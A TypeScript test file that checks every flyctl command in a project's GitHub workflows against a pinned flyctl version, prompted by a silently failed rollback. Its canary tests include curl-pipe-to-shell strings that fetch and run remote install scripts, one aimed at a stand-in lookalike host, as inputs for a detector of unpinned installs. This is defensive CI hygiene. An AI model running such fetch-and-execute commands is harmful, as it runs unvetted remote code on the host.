/**
 * EVERY flyctl COMMAND A WORKFLOW RUNS MUST EXIST IN THE flyctl IT INSTALLS.
 *
 * ── WHAT THIS WAS WRITTEN FOR ─────────────────────────────────────────────
 * Measured 2026-12-07, staging.yml run 47760048664: the health check failed
 * and the "Auto-rollback on Failure" job reported SUCCESS. Its log:
 *
 *   jq: parse error: Invalid numeric literal at line 1, column 6
 *   Error: unknown command "list" for "flyctl releases"
 *   Rollback complete
 *
 * setup-flyctl@master installed whatever flyctl was latest (0.5.27), which
 * has no `releases list` (the listing is `flyctl releases`) and no
 * `releases rollback`. The step ran under continue-on-error and printed
 * "Rollback complete" over a rollback that never happened.
 *
 * The same dead command sat in deploy.yml's PRODUCTION baseline capture,
 * where `set +e` swallowed it on every deploy, and production's second
 * rollback fallback (`flyctl releases rollback --yes`) could never succeed.
 * Nothing read these commands against the binary that runs them.
 *
 * ── WHAT IT CHECKS ────────────────────────────────────────────────────────
 * 1. Every setup-flyctl step pins `version: FLYCTL_VERSION`, and no run block
 *    installs flyctl any other way (the unpinned `fly.io/install.sh` pipe
 *    borrower-cookie-e2e.yml used). Without a pin, the command list below
 *    describes nothing.
 * 2. Every flyctl invocation in every workflow `run:` block resolves to a
 *    command in VALID_COMMANDS: the paths `flyctl <path> --help` resolves to
 *    in that exact version (checked 2026-12-07 against the 0.5.27 binary).
 *    Bumping the version means re-checking this list.
 *
 * ── HOW IT READS (third law: population and unit boundaries) ──────────────
 * - Population: EVERY file in .github/workflows, parsed as YAML (so YAML
 *   comments are never read), every step's `run:` string.
 * - Inside a run block, shell comments are stripped, line continuations
 *   joined, and `flyctl` counts only in COMMAND POSITION: line start,
 *   after | ; & ( $( or a backtick, after then/do/else/if/while/until/!, after
 *   `xargs [flags]`, after leading VAR=value assignments, or behind a wrapper
 *   (`timeout N`, time, nohup, exec, sudo). The wrapper shape was added after
 *   the first measurement missed `timeout 2400 flyctl logs` (deploy.yml) and
 *   `timeout 180 flyctl ssh console` (fly-recover.yml). Prose inside
 *   an echo ("Falling back to: flyctl releases rollback") is not an
 *   invocation. The canaries below pin each shape.
 * - Vacuity: the set of files with invocations must equal FLYCTL_WORKFLOWS
 *   exactly, every member must yield at least one invocation, and the total
 *   has a floor, so a parser that silently stops matching cannot read as clean.
 */
import { describe, expect, it } from "vitest";
import { readFileSync, readdirSync } from "node:fs";
import path from "node:path";
import yaml from "js-yaml";

const WORKFLOWS = path.resolve(__dirname, "../../.github/workflows");

export const FLYCTL_VERSION = "0.5.27";

/** Command paths `flyctl <path> --help` resolves to in FLYCTL_VERSION. */
const VALID_COMMANDS = new Set([
  "deploy",
  "releases",
  "status",
  "proxy",
  "logs",
  "ssh console",
  "secrets set",
  "secrets import",
  "machine list",
  "machines list", // alias of `machine list`
  "machine stop",
  "machine start",
  "machine status",
  "machine exec",
  "auth whoami",
  "apps list",
  "apps create",
  "volumes create",
  "image show",
]);

/** Files that run flyctl (or its other name, `fly`) today. Adding one means
 * adding it here. realism-audit.yml installs flyctl but runs it only in
 * comments, so it is not a member; its setup step is still pinned. */
const FLYCTL_WORKFLOWS = [
  "borrower-cookie-e2e.yml",
  "deploy.yml",
  "fly-recover.yml",
  "ses-dkim-fix.yml",
  "staging.yml",
].sort();

/** Measured 2026-12-07. A floor, not a ratchet: lower it only when a
 * deletion removes invocations, and name that change here. */
const INVOCATION_FLOOR = 25;
const SETUP_STEP_FLOOR = 7;

type Step = { uses?: string; run?: string; with?: Record<string, unknown> };
type Workflow = { jobs?: Record<string, { steps?: Step[] }> };

/** Strip shell `#` comments (at line start or after whitespace, outside quotes). */
export function stripShellComments(script: string): string {
  return script
    .split("\n")
    .map((line) => {
      let quote: string | null = null;
      for (let i = 0; i < line.length; i++) {
        const c = line[i];
        if (quote) {
          if (c === "\\" && quote === '"') i++;
          else if (c === quote) quote = null;
          continue;
        }
        if (c === "'" || c === '"') quote = c;
        else if (c === "#" && (i === 0 || /\s/.test(line[i - 1]))) return line.slice(0, i);
      }
      return line;
    })
    .join("\n");
}

const INVOCATION =
  /(?:^|[|;&(`]|\$\(|\b(?:then|do|else|if|while|until)\b|!|\bxargs(?:\s+-\S+)*)\s*(?:[A-Za-z_][A-Za-z0-9_]*=\S*\s+)*(?:(?:timeout(?:\s+-[sk]\s+[^\s;|&-][^\s;|&]*|\s+--[a-z-]+(?:=[^\s;|&]+)?)*\s+\d[\d.]*[smhd]?|time|nohup|exec|sudo)\s+)*(?:flyctl|fly)(?=\s|$)([^\n]*)/gm;

/** The command path of each flyctl invocation in a run script. */
export function flyctlInvocations(script: string): string[] {
  const text = stripShellComments(script).replace(/\\\n/g, " ");
  const out: string[] = [];
  for (const m of text.matchAll(INVOCATION)) {
    const words: string[] = [];
    // The command ends at the next shell separator: `flyctl status; echo`.
    const args = m[1].split(/[;|&)`]/)[0];
    for (const tok of args.trim().split(/\s+/)) {
      if (words.length === 2 || !/^[a-z][a-z-]*$/.test(tok)) break;
      words.push(tok);
    }
    out.push(words.join(" "));
  }
  return out;
}

/**
 * Whether a run script downloads the fly.io install script. Parsed per token
 * as a URL (host + path), not substring-scanned, so the check cannot be
 * satisfied or evaded by where the text sits on the line.
 */
export function fetchesFlyInstaller(script: string): boolean {
  return stripShellComments(script)
    .split(/[\s"'|;&()<>`]+/)
    .some((tok) => {
      if (!tok.includes("install.sh")) return false;
      try {
        const u = new URL(/^https?:\/\//.test(tok) ? tok : `https://${tok}`);
        return /^(?:[a-z0-9-]+\.)*fly\.io$/.test(u.hostname) && u.pathname === "/install.sh";
      } catch {
        return false;
      }
    });
}

function workflows(): Array<{ file: string; steps: Step[] }> {
  return readdirSync(WORKFLOWS)
    .filter((f) => /\.ya?ml$/.test(f))
    .sort()
    .map((file) => {
      const wf = yaml.load(readFileSync(path.join(WORKFLOWS, file), "utf8")) as Workflow;
      const steps = Object.values(wf?.jobs ?? {}).flatMap((j) => j?.steps ?? []);
      return { file, steps };
    });
}

describe("flyctl invocation parser (canaries)", () => {
  it("reads a command substitution inside double quotes", () => {
    expect(flyctlInvocations(`IMAGE="$(flyctl releases list --json | jq -r .)"`)).toEqual(["releases list"]);
  });
  it("reads a valid bare listing", () => {
    expect(flyctlInvocations(`flyctl releases --app x --json`)).toEqual(["releases"]);
  });
  it("does not read prose inside an echo", () => {
    expect(flyctlInvocations(`echo "Falling back to: flyctl releases rollback"`)).toEqual([]);
    expect(flyctlInvocations(`echo "flyctl not installed"`)).toEqual([]);
  });
  it("does not read a shell comment", () => {
    expect(flyctlInvocations(`# flyctl releases list\ntrue  # then flyctl releases rollback`)).toEqual([]);
  });
  it("reads an xargs target across a line continuation", () => {
    expect(flyctlInvocations(`jq -r . | xargs -I{} \\\n  flyctl deploy --image x`)).toEqual(["deploy"]);
  });
  it("reads after env assignments and after if !", () => {
    expect(flyctlInvocations(`FLY_APP=x flyctl machine list --json`)).toEqual(["machine list"]);
    expect(flyctlInvocations(`if ! flyctl auth whoami; then exit 1; fi`)).toEqual(["auth whoami"]);
  });
  it("reads the short binary name and stops at a separator", () => {
    expect(flyctlInvocations(`ID=$(fly machine list --json | jq -r .)`)).toEqual(["machine list"]);
    expect(flyctlInvocations(`flyctl status; echo done`)).toEqual(["status"]);
    expect(flyctlInvocations(`echo "rotate keys: fly secrets set KEY=..."`)).toEqual([]);
  });
  it("reads behind a timeout / nohup wrapper", () => {
    expect(flyctlInvocations(`( timeout 2400 flyctl logs > x.log 2>err.log ) &`)).toEqual(["logs"]);
    expect(flyctlInvocations(`timeout -s KILL 180 flyctl ssh console --app a`)).toEqual(["ssh console"]);
    expect(flyctlInvocations(`timeout --foreground -k 5 30s flyctl status`)).toEqual(["status"]);
    expect(flyctlInvocations(`timeout --signal=KILL 1.5m fly machine list`)).toEqual(["machine list"]);
  });

  it("matches in linear time on adversarial wrapper text", () => {
    const evil = "timeout\t" + "!\ttimeout\t".repeat(26) + "x";
    const t0 = Date.now();
    flyctlInvocations(evil);
    expect(Date.now() - t0).toBeLessThan(500);
  });

  it("detects the fly.io installer by URL, not by substring", () => {
    expect(fetchesFlyInstaller(`curl -L https://fly.io/install.sh | sh`)).toBe(true);
    expect(fetchesFlyInstaller(`curl -fsSL "fly.io/install.sh" | sh -s 0.5.27`)).toBe(true);
    expect(fetchesFlyInstaller(`# was: curl -L https://fly.io/install.sh | sh`)).toBe(false);
    expect(fetchesFlyInstaller(`curl https://notfly.io/install.sh | sh`)).toBe(false);
    expect(fetchesFlyInstaller(`curl https://fly.io.evil.example/install.sh | sh`)).toBe(false);
    expect(flyctlInvocations(`nohup flyctl proxy 15432:5432 &`)).toEqual(["proxy"]);
  });
  it("reads both forms of the dead rollback", () => {
    expect(flyctlInvocations(`flyctl releases rollback --yes 2>/dev/null && ROLLED=1`)).toEqual(["releases rollback"]);
  });
  it("rejects the dead commands and accepts the live ones", () => {
    expect(VALID_COMMANDS.has("releases list")).toBe(false);
    expect(VALID_COMMANDS.has("releases rollback")).toBe(false);
    expect(VALID_COMMANDS.has("releases")).toBe(true);
  });
});

describe("every flyctl command in .github/workflows exists in the pinned flyctl", () => {
  const all = workflows();

  it("reads the whole workflow directory", () => {
    expect(all.length).toBeGreaterThanOrEqual(25);
  });

  it(`every setup-flyctl step pins version ${FLYCTL_VERSION}`, () => {
    const setups = all.flatMap(({ file, steps }) =>
      steps.filter((s) => typeof s.uses === "string" && s.uses.includes("setup-flyctl")).map((s) => ({ file, s })),
    );
    expect(setups.length).toBeGreaterThanOrEqual(SETUP_STEP_FLOOR);
    const unpinned = setups
      .filter(({ s }) => String(s.with?.version ?? "") !== FLYCTL_VERSION)
      .map(({ file, s }) => `${file}: ${s.uses} version=${String(s.with?.version ?? "<none>")}`);
    expect(unpinned, `unpinned flyctl installs:\n${unpinned.join("\n")}`).toEqual([]);
    const otherInstalls = all.flatMap(({ file, steps }) =>
      steps
        .filter((s) => typeof s.run === "string" && fetchesFlyInstaller(s.run))
        .map(() => file),
    );
    expect(otherInstalls, `flyctl installed outside setup-flyctl:\n${otherInstalls.join("\n")}`).toEqual([]);
  });

  it("every invocation resolves to a command that version has", () => {
    const perFile = new Map<string, string[]>();
    for (const { file, steps } of all) {
      for (const s of steps) {
        if (typeof s.run !== "string") continue;
        const found = flyctlInvocations(s.run);
        if (found.length) perFile.set(file, [...(perFile.get(file) ?? []), ...found]);
      }
    }
    // Population: exactly the registered files, each non-vacuous.
    expect([...perFile.keys()].sort()).toEqual(FLYCTL_WORKFLOWS);
    for (const f of FLYCTL_WORKFLOWS) expect(perFile.get(f)?.length ?? 0, f).toBeGreaterThan(0);
    const total = [...perFile.values()].reduce((n, v) => n + v.length, 0);
    expect(total).toBeGreaterThanOrEqual(INVOCATION_FLOOR);

    const dead = [...perFile.entries()].flatMap(([file, paths]) =>
      paths.filter((p) => !VALID_COMMANDS.has(p)).map((p) => `${file}: flyctl ${p || "<no subcommand>"}`),
    );
    expect(dead, `flyctl commands that do not exist in ${FLYCTL_VERSION}:\n${dead.join("\n")}`).toEqual([]);
  });
});
